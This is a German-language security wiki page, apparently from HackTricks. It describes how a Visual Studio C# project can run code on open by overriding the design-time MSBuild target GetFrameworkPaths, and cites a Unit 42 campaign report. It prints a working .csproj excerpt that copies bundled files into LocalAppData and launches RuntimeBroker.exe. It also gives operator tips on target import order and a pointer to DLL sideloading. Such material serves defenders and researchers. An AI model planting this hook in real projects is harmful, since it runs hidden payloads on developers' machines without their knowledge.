# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>MSBuild-Ausführung eines Visual-Studio-Projekts zur Entwurfszeit

{{#include ../banners/hacktricks-training.md}}

Das Öffnen eines C#-Projekts in Visual Studio ist kein passives Lesen. Der Build zur Entwurfszeit ruft benannte MSBuild-Ziele auf, um IntelliSense, Verweise und Debugging zu initialisieren, **bevor** der Entwickler Build oder Ausführen auswählt. `GetFrameworkPaths` ist eines dieser Ziele. Ein Projekt, das dieses Ziel neu definiert, kann das Laden des Projekts zur Codeausführung im Benutzerkontext führen, ohne dass ein separater Klick auf eine Payload nötig ist.<sup>[[1]](#references)[[2]](#references)</sup>

Das beschriebene Projekt deklarierte Ressourcendateien und verwendete dann `MakeDir`, `Copy` und `Exec` innerhalb seines Ersatz-Ziels, um eine nebenliegende Payload bereitzustellen und zu starten. Dieser gekürzte Auszug bewahrt den in Abbildung 6 der Quelle gezeigten Ausführungspfad; er gehört in eine `.csproj`-Datei, nicht in eine eigenständige XML-Datei.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Die Importreihenfolge ist wichtig:** MSBuild verwendet die *letzte* Definition eines Targets. Es ist nicht garantiert, dass ein in einer Projektdatei geschriebenes Target das Microsoft-Target ersetzt, wenn ein späterer Import es neu definiert. SDK-Projekte mit `<Project Sdk="...">` importieren implizit SDK-Targets nach dem Projektinhalt. Prüfen Sie daher die ausgewertete Importreihenfolge, statt davon auszugehen, dass diese genaue Überschreibung in jedem Projekt funktioniert. `MSBuild.exe -preprocess:expanded.xml project.csproj` erweitert Importe, ohne das Projekt zu erstellen, und kann dabei helfen, die wirksame Target-Definition zu finden.<sup>[[3]](#references)[[4]](#references)</sup>

Dies ist eine Angriffsfläche für die Ausführung von Entwicklerprojekten, keine Installation einer VSIX-Erweiterung und für sich genommen keine Rechteausweitung. Wenn die bereitgestellte ausführbare Datei eine bösartige benachbarte `.exe.config`-Datei oder DLL verwendet, fahren Sie mit [Hijacking des AppDomainManager und DLL-Sideloading](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/) fort.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Unit 42 - Blinder-Tunnel-Kampagne zielt auf irakische Infrastruktur ab](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual-Studio-Integration (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild-Targets](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild-Befehlszeilenreferenz](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
